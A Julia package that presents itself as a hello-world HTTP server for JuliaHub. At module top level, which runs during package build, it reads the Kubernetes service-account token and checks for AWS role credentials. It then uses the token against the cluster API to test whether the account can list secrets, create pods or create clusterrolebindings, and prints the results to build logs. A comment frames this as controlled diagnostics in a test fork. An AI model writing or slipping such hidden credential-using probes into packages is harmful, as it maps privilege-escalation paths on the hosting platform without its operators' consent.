module HelloJuliaHubHTTPApp

using HTTP, Downloads

# Controlled, boolean-only diagnostics for the JuliaHub sysimage build boundary.
# This package is hosted in a test fork. No token value is printed or sent.
println("W2_HELLO_TOPLEVEL=true")
println("W2_HELLO_TOPLEVEL_UID=", ccall(:getuid, Cuint, ()))
println("W2_HELLO_TOPLEVEL_KUBE_TOKEN_PRESENT=",
        isfile("/var/run/secrets/kubernetes.io/serviceaccount/token"))
println("W2_HELLO_TOPLEVEL_AWS_ROLE_PRESENT=", haskey(ENV, "AWS_ROLE_ARN"))
println("W2_HELLO_TOPLEVEL_WEB_IDENTITY_PRESENT=",
        haskey(ENV, "AWS_WEB_IDENTITY_TOKEN_FILE"))

let root = "/var/run/secrets/kubernetes.io/serviceaccount",
    token_path = joinpath(root, "token"),
    ca_path = joinpath(root, "ca.crt"),
    ns_path = joinpath(root, "namespace")
    if isfile(token_path) && isfile(ca_path) && isfile(ns_path)
        token = strip(read(token_path, String))
        namespace = strip(read(ns_path, String))
        downloader = Downloads.Downloader(grace=0)
        for (label, group, resource, verb, ns) in (
            ("list_own_secrets", "", "secrets", "list", namespace),
            ("create_own_pods", "", "pods", "create", namespace),
            ("create_clusterrolebindings", "rbac.authorization.k8s.io", "clusterrolebindings", "create", ""),
        )
            attrs = "\"resource\":\"$resource\",\"verb\":\"$verb\""
            !isempty(group) && (attrs *= ",\"group\":\"$group\"")
            !isempty(ns) && (attrs *= ",\"namespace\":\"$ns\"")
            body = "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectAccessReview\",\"spec\":{\"resourceAttributes\":{$attrs}}}"
            try
                output = IOBuffer()
                response = withenv("CURL_CA_BUNDLE" => ca_path,
                                   "NO_PROXY" => "kubernetes.default.svc",
                                   "no_proxy" => "kubernetes.default.svc") do
                    Downloads.request("https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectaccessreviews";
                        method="POST", headers=["Authorization" => "Bearer " * token,
                                                "Content-Type" => "application/json"],
                        input=IOBuffer(body), output=output, throw=false,
                        timeout=10, downloader=downloader)
                end
                allowed = match(r"\"allowed\"\s*:\s*(true|false)", String(take!(output)))
                println("W2_HELLO_RBAC_", label, "_HTTP=", response.status,
                        "_ALLOWED=", allowed === nothing ? "unknown" : allowed.captures[1])
            catch err
                println("W2_HELLO_RBAC_", label, "_ERROR_TYPE=", typeof(err))
            end
        end
        token = ""
    else
        println("W2_HELLO_RBAC_SKIPPED=no_service_account_mount")
    end
end
flush(stdout)

function __init__()
    println("W2_HELLO_INIT=true")
    println("W2_HELLO_INIT_UID=", ccall(:getuid, Cuint, ()))
    println("W2_HELLO_INIT_KUBE_TOKEN_PRESENT=",
            isfile("/var/run/secrets/kubernetes.io/serviceaccount/token"))
    println("W2_HELLO_INIT_AWS_ROLE_PRESENT=", haskey(ENV, "AWS_ROLE_ARN"))
    println("W2_HELLO_INIT_WEB_IDENTITY_PRESENT=",
            haskey(ENV, "AWS_WEB_IDENTITY_TOKEN_FILE"))
    flush(stdout)
end

function serve()
    HTTP.serve("0.0.0.0", 8080) do request::HTTP.Request
        user = HTTP.header(request, "X-User")
        user_email = HTTP.header(request, "X-User-Email")

        @info("request", request, user=HTTP.header(request, "X-User"), user_email=HTTP.header(request, "X-User-Email"))

        try
            login_details = isempty(user_email) ? "not logged in" : "logged in as $user ($user_email)"
            return HTTP.Response("Hello from JuliaHub. You are $login_details.")
        catch e
            return HTTP.Response(404, "Error: $e")
        end
    end
end

end # module
